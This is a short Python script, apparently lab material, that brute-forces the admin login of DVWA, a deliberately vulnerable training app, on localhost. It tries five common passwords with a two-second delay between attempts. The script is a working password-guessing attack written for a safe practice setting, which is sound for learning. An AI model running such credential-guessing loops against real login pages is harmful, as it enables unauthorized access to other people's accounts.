# brute.py — run inside your VM (python3)
import requests, time

login_url = "http://127.0.0.1/dvwa/login.php"
user = "admin"
passwords = ["password","admin","123456","letmein","dvwa"]  # small controlled list

s = requests.Session()
for pwd in passwords:
    data = {"username": user, "password": pwd, "Login": "Login"}
    r = s.post(login_url, data=data)
    if "Welcome to DVWA" in r.text or "Login failed" not in r.text:
        print("Success:", pwd)
        break
    print("Tried:", pwd)
    time.sleep(2)  # rate-limit: 2 seconds between attempts
